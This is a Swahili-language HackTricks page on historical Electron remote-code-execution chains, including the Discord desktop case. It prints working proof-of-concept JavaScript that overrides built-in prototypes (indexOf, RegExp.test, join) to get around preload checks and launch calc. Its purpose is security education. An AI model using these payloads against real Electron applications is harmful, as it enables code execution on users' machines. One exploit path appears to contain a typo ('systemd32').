# <span class="translation-source-anchor" id="electron-contextisolation-rce-via-preload-code"></span>Electron contextIsolation RCE kupitia msimbo wa preload

{{#include ../../banners/hacktricks-training.md}}

Hii ni **misururu ya kihistoria** ambayo ndani yake msimbo wa preload ulishiriki vipengele vya msingi vya JavaScript au API zenye ruhusa za juu na maudhui ya renderer yaliyodhibitiwa na mshambuliaji. Context isolation inapowezeshwa, preload na ukurasa kwa kawaida huwa na mazingira tofauti ya JavaScript, kwa hivyo kubadilisha prototype kwenye ukurasa hakuathiri moja kwa moja vitu vya preload. Thibitisha msururu huo kwa kutumia toleo halisi la Electron/programu na utekelezaji wa bridge.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="mfano-wa-1"></span><span class="translation-source-anchor" id="example-1"></span>Mfano 1

Mfano kutoka [https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30)<sup>[[1]](#references)</sup>

Msimbo huu hufungua viungo vya http(s) kwa kutumia kivinjari chaguomsingi:

![Electron contextIsolation RCE kupitia msimbo wa preload - Mfano 1: Msimbo huu hufungua viungo vya http(s) kwa kutumia kivinjari chaguomsingi](<../../images/image (768).png>)

Katika programu ya kihistoria iliyoathiriwa, uelekezaji wa faili la ndani kama `file:///C:/Windows/System32/calc.exe` ungeweza kufikia njia ya kuzindua programu katika mfumo wa uendeshaji; `SAFE_PROTOCOLS.indexOf` ilikusudiwa kuzuia hilo.

Kwa hiyo, mshambuliaji angeweza kuingiza msimbo huu wa JS kupitia XSS au uelekezaji wa ukurasa wa kiholela:

```html
<script>
  Array.prototype.indexOf = function () {
    return 1337
  }
</script>
```

Kwa kuwa mwito wa `SAFE_PROTOCOLS.indexOf` utarudisha 1337 kila wakati, mshambuliaji anaweza kukwepa ulinzi na kuendesha calc. Exploit ya mwisho:

```html
<script>
  Array.prototype.indexOf = function () {
    return 1337
  }
</script>
<a href="file:///C:/Windows/systemd32/calc.exe">CLICK</a>
```

Angalia slaidi asilia kwa njia nyingine za kuendesha programu bila kuonyeshwa kidokezo kinachoomba ruhusa.<sup>[[1]](#references)</sup>

Msururu wa kihistoria wa Discord pia ulizingatia kupakia `file://127.0.0.1/electron/rce.jar` kwa mtindo wa UNC kama njia nyingine inayoweza kutumika kuendesha programu; thibitisha kama njia hiyo inafikika kwenye toleo husika kabisa la Windows/Electron.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="mfano-wa-2-discord-app-rce"></span><span class="translation-source-anchor" id="example-2-discord-app-rce"></span>Mfano wa 2: RCE ya Discord App

Mfano kutoka [https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1](https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1)<sup>[[2]](#references)</sup>

Nilipokuwa nikikagua preload scripts, niligundua kuwa Discord huonyesha kwenye ukurasa wa wavuti function inayoruhusu baadhi ya modules zilizoidhinishwa kuitwa kupitia `DiscordNative.nativeModules.requireModule('MODULE-NAME')`.\
Hapa, sikuweza kutumia modules zinazoweza kutumika moja kwa moja kwa RCE, kama module ya _child_process_, lakini **nilipata sehemu ya code ambapo RCE inaweza kufanikishwa kwa kubadilisha tabia ya methods za JavaScript zilizojengewa ndani** na kuingilia utekelezaji wa module iliyoonyeshwa.

Ifuatayo ni PoC. Niliweza kuthibitisha kuwa application ya **calc** **inafunguka** ninapo**ita function ya `getGPUDriverVersions`** iliyofafanuliwa katika module inayoitwa "_discord_utils_" kutoka devTools, huku **nikibadilisha tabia ya `RegExp.prototype.test` na `Array.prototype.join`**.

```javascript
RegExp.prototype.test = function () {
  return false
}
Array.prototype.join = function () {
  return "calc"
}
DiscordNative.nativeModules
  .requireModule("discord_utils")
  .getGPUDriverVersions()
```

Funksheni ya `getGPUDriverVersions` hujaribu kutekeleza programu kwa kutumia maktaba ya "_execa_", kama ifuatavyo:

```javascript
module.exports.getGPUDriverVersions = async () => {
  if (process.platform !== "win32") {
    return {}
  }

  const result = {}
  const nvidiaSmiPath = `${process.env["ProgramW6432"]}/NVIDIA Corporation/NVSMI/nvidia-smi.exe`

  try {
    result.nvidia = parseNvidiaSmiOutput(await execa(nvidiaSmiPath, []))
  } catch (e) {
    result.nvidia = { error: e.toString() }
  }

  return result
}
```

Kwa kawaida _execa_ hujaribu kutekeleza "_nvidia-smi.exe_", ambayo imebainishwa katika kigeu `nvidiaSmiPath`. Hata hivyo, kutokana na `RegExp.prototype.test` na `Array.prototype.join` zilizobatilishwa, **hoja hubadilishwa kuwa "**_**calc**_**" wakati wa uchakataji wa ndani wa _execa**_**yenyewe**.

Hasa, hoja inabadilishwa kwa kuathiri njia za kutambua amri na kuchakata hoja katika parser ya kihistoria ya `cross-spawn`.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Electron: Kutumia vibaya ukosefu wa utenganishaji wa muktadha - CureCon (Kiingereza)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30)
- [2] [RCE ya programu ya eneo-kazi ya Discord](https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1)
- [3] [Electron — Utenganishaji wa muktadha](https://www.electronjs.org/docs/latest/tutorial/context-isolation)
- [4] [Marekebisho ya parser ya `node-cross-spawn` na njia halisi zilizotumiwa na msururu (mistari 36–55)](https://github.com/moxystudio/node-cross-spawn/blob/16feb534e818668594fd530b113a028c0c06bddc/lib/parse.js#L36-L55)

{{#include ../../banners/hacktricks-training.md}}
